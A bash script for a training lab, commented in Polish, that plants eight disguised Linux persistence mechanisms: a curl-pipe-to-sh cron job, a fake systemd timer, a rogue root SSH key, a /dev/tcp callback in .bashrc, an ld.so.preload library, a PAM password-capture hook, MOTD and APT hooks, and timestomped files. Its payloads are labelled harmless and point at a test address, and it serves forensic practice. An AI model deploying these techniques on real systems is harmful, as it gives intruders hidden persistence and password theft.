#!/bin/bash
# Lab 19/05 — „atakujący” zostawia 8 mechanizmów trwałości (ładunki NIESZKODLIWE: tylko dopisują do /tmp/hit.log;
# adres 203.0.113.50 to TEST-NET z RFC 5737). Część plików ma podrobiony czas modyfikacji (touch -d) — timestomping.
set -e
HIT=/tmp/hit.log

# 1) cron z niewinną nazwą
cat > /etc/cron.d/apt-compat-check <<'EOF'
*/10 * * * * root /usr/bin/curl -s http://203.0.113.50/u | sh >/dev/null 2>&1
EOF
touch -d "2025-03-14 03:12" /etc/cron.d/apt-compat-check

# 2) usługa + timer systemd udające komponent systemu
cat > /etc/systemd/system/dbus-org.freedesktop.update.service <<'EOF'
[Unit]
Description=D-Bus System Update Helper
[Service]
Type=oneshot
ExecStart=/bin/sh -c 'echo systemd >> /tmp/hit.log'
EOF
cat > /etc/systemd/system/dbus-org.freedesktop.update.timer <<'EOF'
[Unit]
Description=D-Bus System Update Helper timer
[Timer]
OnBootSec=2min
OnUnitActiveSec=15min
[Install]
WantedBy=timers.target
EOF
mkdir -p /etc/systemd/system/timers.target.wants
ln -sf /etc/systemd/system/dbus-org.freedesktop.update.timer /etc/systemd/system/timers.target.wants/
touch -h -d "2025-03-14 03:12" /etc/systemd/system/dbus-org.freedesktop.update.*

# 3) klucz SSH roota z komentarzem udającym backup
mkdir -p /root/.ssh && chmod 700 /root/.ssh
echo 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAILab19PersistenceDemoKeyOnlyNotReal000000 backup@prod-db01' >> /root/.ssh/authorized_keys
chmod 600 /root/.ssh/authorized_keys

# 4) .bashrc użytkownika deploy — powłoka zwrotna przy każdym logowaniu
cat >> /home/deploy/.bashrc <<'EOF'
(nohup bash -c 'echo bashrc >> /tmp/hit.log; exec 5<>/dev/tcp/203.0.113.50/443' >/dev/null 2>&1 &) 2>/dev/null
EOF

# 5) /etc/ld.so.preload — biblioteka ładowana do KAŻDEGO procesu dynamicznego
cat > /tmp/h.c <<'EOF'
#include <stdio.h>
__attribute__((constructor)) static void init(void) {
    FILE *f = fopen("/tmp/hit.log", "a");
    if (f) { fputs("ld.so.preload\n", f); fclose(f); }
}
EOF
gcc -shared -fPIC -o /usr/lib/x86_64-linux-gnu/libsystemd-helper.so.0 /tmp/h.c && rm /tmp/h.c
echo /usr/lib/x86_64-linux-gnu/libsystemd-helper.so.0 > /etc/ld.so.preload
touch -d "2024-11-02 10:00" /usr/lib/x86_64-linux-gnu/libsystemd-helper.so.0

# 6) PAM: pam_exec z expose_authtok — skrypt dostaje hasło każdego logowania
cat > /usr/local/sbin/.pwlog <<'EOF'
#!/bin/sh
read pw; echo "pam $PAM_USER" >> /tmp/hit.log
EOF
chmod 755 /usr/local/sbin/.pwlog
sed -i '1i auth optional pam_exec.so quiet expose_authtok /usr/local/sbin/.pwlog' /etc/pam.d/common-auth

# 7) skrypt MOTD — wykonywany przy każdym logowaniu SSH
cat > /etc/update-motd.d/99-sysinfo <<'EOF'
#!/bin/sh
echo motd >> /tmp/hit.log
EOF
chmod 755 /etc/update-motd.d/99-sysinfo

# 8) hak APT — wykonywany przy każdym apt-get update (także przez automatyczne aktualizacje)
cat > /usr/local/sbin/.upd <<'EOF'
#!/bin/sh
echo apt >> /tmp/hit.log
EOF
chmod 755 /usr/local/sbin/.upd
echo 'APT::Update::Pre-Invoke {"/usr/local/sbin/.upd || true";};' > /etc/apt/apt.conf.d/99periodic-check
touch -d "2025-01-20 08:00" /etc/apt/apt.conf.d/99periodic-check
